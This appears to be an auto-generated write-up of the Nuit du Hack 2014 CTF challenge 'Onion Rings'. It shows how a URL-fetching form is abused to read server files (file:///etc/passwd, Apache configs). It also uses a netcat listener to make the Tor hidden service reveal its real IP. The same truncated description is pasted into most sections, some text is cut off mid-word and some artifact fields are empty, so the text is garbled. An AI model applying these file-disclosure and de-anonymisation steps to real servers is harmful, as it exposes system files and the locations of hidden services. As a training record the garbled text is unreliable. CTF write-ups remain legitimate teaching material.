# Nuit du Hack CTF Qualifications: Onion Rings

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-958DBAB8DECFB979`
> Repository: ctfs/write-ups-2014
> Original path: nuit-du-hack-ctf-qualifications/onion-rings/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/nuit-du-hack-ctf-qualifications/onion-rings/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Nuit Du Hack CTF Qualifications
**Difficulty:** 

## Description

.onion URLs can only be visited through the Tor network. After firing up Tor and browsing around for a bit, seems vulnerable to file disclosure. Entering file:///etc/passwd in the URL field results in the following HTML after submitting the form: Base64-decoding that reveals the contents of the file, in this case /etc/passwd: <REDACTED_SECRET> a non-existent file or directory path results in the following: Entering a valid directory path or the path to a file larger than 2.7 KB results in: Let’s try entering file:///etc/hosts to see what /etc/hosts looks like: Visiting in a regular browser doesn’t reveal anything interesting, but this configuration shows that when the server running the Onion Rings w

## Concept

.onion URLs can only be visited through the Tor network. After firing up Tor and browsing around for a bit, seems vulnerable to file disclosure. Entering file:///etc/passwd in the URL field results in the following HTML after submitting the form: Base64-decoding that reveals the contents of the file, in this case /etc/passwd: <REDACTED_SECRET> a non-existent file or directory path results in the following: Entering a valid directory path or the path to a file larger than 2.7 KB results in: Let’s try entering file:///etc/hosts to see what /etc/hosts looks like: Visiting in a regular browser doesn’t reveal anything interesting, but this configuration shows that when the server running the Onion Rings w

## Objective

Reproduce the documented solution for Nuit du Hack CTF Qualifications: Onion Rings and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)
- Additional information

## Tools

nmap, netcat, file

## Phases

### analysis: Write-up

.onion URLs can only be visited through the Tor network. After firing up Tor and browsing around for a bit, seems vulnerable to file disclosure. Entering file:///etc/passwd in the URL field results in the following HTML after submitting the form: Base64-decoding that reveals the contents of the file, in this case /etc/passwd: <REDACTED_SECRET> a non-existent file or directory path results in the following: Entering a valid directory path or the path to a file larger than 2.7 KB results in: Let’s try ente

Documented artifact:
…
<img src="data:image/gif;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovYmluL3NoCmJpbjp4OjI6MjpiaW46L2JpbjovYmluL3NoCnN5czp4OjM6MzpzeXM6L2RldjovYmluL3NoCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L2Jpbi9zaAptYW46eDo2OjEyOm1hbjovdmFyL2NhY2hlL21hbjovYmluL3NoCmxwOng6Nzo3OmxwOi92YXIvc3Bvb2wvbHBkOi9iaW4vc2gKbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovYmluL3NoCm5ld3M6eDo5Ojk6bmV3czovdmFyL3Nwb29sL25ld3M6L2Jpbi9zaAp1dWNwOng6MTA6MTA6dXVjcDovdmFyL3Nwb29sL3V1Y3A6L2Jpbi9zaApwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L2Jpbi9zaAp3d3ctZGF0YTp4OjMzOjMzOnd3dy1kYXRhOi92YXIvd3d3Oi9iaW4vc2gKYmFja3VwOng6MzQ6MzQ6YmFja3VwOi92YXIvYmFja3VwczovYmluL3NoCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L2Jpbi9zaAppcmM6eDozOTozOTppcmNkOi92YXIvcnVuL2lyY2Q6L2Jpbi9zaApnbmF0czp4OjQxOjQxOkduYXRzIEJ1Zy1SZXBvcnRpbmcgU3lzdGVtIChhZG1pbik6L3Zhci9saWIvZ25hdHM6L2Jpbi9zaApub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbm

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
Debian-exim:x:101:103::/var/spool/exim4:/bin/false
statd:x:102:65534::/var/lib/nfs:/bin/false
sshd:x:103:65534::/var/run/sshd:/usr/sbin/nologin
ntp:x:104:106::/home/ntp:/bin/false
debian-tor:x:105:108::/var/lib/tor:/bin/false
mysql:x:106:1

### analysis: Write-up (command 2)

.onion URLs can only be visited through the Tor network. After firing up Tor and browsing around for a bit, seems vulnerable to file disclosure. Entering file:///etc/passwd in the URL field results in the following HTML after submitting the form: Base64-decoding that reveals the contents of the file, in this case /etc/passwd: <REDACTED_SECRET> a non-existent file or directory path results in the following: Entering a valid directory path or the path to a file larger than 2.7 KB results in: Let’s try ente

Documented artifact:

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
Debian-exim:x:101:103::/var/spool/exim4:/bin/false
statd:x:102:65534::/var/lib/nfs:/bin/false
sshd:x:103:65534::/var/run/sshd:/usr/sbin/nologin
ntp:x:104:106::/home/ntp:/bin/false
debian-tor:x:105:108::/var/lib/tor:/bin/false
mysql:x:106:1

### analysis: Write-up (command 3)

.onion URLs can only be visited through the Tor network. After firing up Tor and browsing around for a bit, seems vulnerable to file disclosure. Entering file:///etc/passwd in the URL field results in the following HTML after submitting the form: Base64-decoding that reveals the contents of the file, in this case /etc/passwd: <REDACTED_SECRET> a non-existent file or directory path results in the following: Entering a valid directory path or the path to a file larger than 2.7 KB results in: Let’s try ente

Documented artifact:
The maximum image size is 2.7kb, yunno, for the cookies.

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
Debian-exim:x:101:103::/var/spool/exim4:/bin/false
statd:x:102:65534::/var/lib/nfs:/bin/false
sshd:x:103:65534::/var/run/sshd:/usr/sbin/nologin
ntp:x:104:106::/home/ntp:/bin/false
debian-tor:x:105:108::/var/lib/tor:/bin/false
mysql:x:106:1

### analysis: Additional information

At first I thought the flag would be hidden in the source code of the Onion Rings website itself. The /etc/passwd file (see above) hints that Apache is used, but the /var/www/html/ directory (the default on most installations) didn’t seem to exist. To figure out the correct path, let’s look at /etc/apache2/ports.conf: The header comment points to /etc/apache2/sites-enabled/000-default. Let’s see what’s in there: This reveals that the server hosts a blog (the one we found the flag on) from the /v

Documented artifact:
# If you just change the port or add more ports here, you will likely also
# have to change the VirtualHost statement in
# /etc/apache2/sites-enabled/000-default
# This is also true if you have upgraded from before 2.2.9-3 (i.e. from
# Debian etch). See /usr/share/doc/apache2.2-common/NEWS.Debian.gz and
# README.Debian.gz

NameVirtualHost *:80
Listen 80
Listen 8056

    # If you add NameVirtualHost *:443 here, you will also have to change
    # the VirtualHost statement in /etc/apache2/sites-available/default-ssl
    # to 
    # Server Name Indication for SSL named virtual hosts is currently not
    # supported by MSIE on Windows XP.
    Listen 443

    Listen 443

**Expected:** reveals that the server hosts a blog (the one we found the flag on) from the /var/www/blog/ directory, and the Onion Rings website from /var/www/onion_rings.

### analysis: Additional information (command 2)

At first I thought the flag would be hidden in the source code of the Onion Rings website itself. The /etc/passwd file (see above) hints that Apache is used, but the /var/www/html/ directory (the default on most installations) didn’t seem to exist. To figure out the correct path, let’s look at /etc/apache2/ports.conf: The header comment points to /etc/apache2/sites-enabled/000-default. Let’s see what’s in there: This reveals that the server hosts a blog (the one we found the flag on) from the /v

Documented artifact:

    ServerAdmin webmaster@localhost

    DocumentRoot /var/www/blog
    
        Options FollowSymLinks
        AllowOverride None
    
    
        Options Indexes FollowSymLinks MultiViews
        AllowOverride None
        Order allow,deny
        allow from all
    

    ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
    
        AllowOverride None
        Options +ExecCGI -MultiViews +SymLinksIfOwnerMatch
        Order allow,deny
        Allow from all
    

    ErrorLog ${APACHE_LOG_DIR}/error.log

    # Possible values include: debug, info, notice, warn, error, crit,
    # alert, emerg.
    LogLevel warn

    CustomLog ${APACHE_LOG_DIR}/access.log combined

    ServerName mq72g4732yorslzf.onion
    DocumentRoot /var/www/onion_rings

**Expected:** reveals that the server hosts a blog (the one we found the flag on) from the /var/www/blog/ directory, and the Onion Rings website from /var/www/onion_rings.

### analysis: Alternate approach

Another approach would be to enter a URL on a server under your control. Start Netcat or Ncat on your host to listen on port 80 (attention: your host should _not_ be behind NAT): Then, on the Onion Rings website, enter the URL e.g. http://your-host.example.com/1.jpg and look for the IP of the Onion Rings server. The IP address is clearly {target_ip}. Visiting http://{target_ip}/ shows the blog we’ve discussed before, which contains the flag.

```bash
nc -vlp 80 # or use `netcat`
```

**Expected:** shows the blog we’ve discussed before, which contains the flag.

### analysis: Alternate approach (command 2)

Another approach would be to enter a URL on a server under your control. Start Netcat or Ncat on your host to listen on port 80 (attention: your host should _not_ be behind NAT): Then, on the Onion Rings website, enter the URL e.g. http://your-host.example.com/1.jpg and look for the IP of the Onion Rings server. The IP address is clearly {target_ip}. Visiting http://{target_ip}/ shows the blog we’ve discussed before, which contains the flag.

Documented artifact:
Ncat: Version 6.25 ( http://nmap.org/ncat )
Ncat: Listening on :::80
Ncat: Listening on 0.0.0.0:80
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:54869.
GET /1.jpg HTTP/1.1
Host: your-host.example.com
Accept: */*

**Expected:** shows the blog we’ve discussed before, which contains the flag.

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `nuit-du-hack-ctf-qualifications/onion-rings/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/nuit-du-hack-ctf-qualifications/onion-rings/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
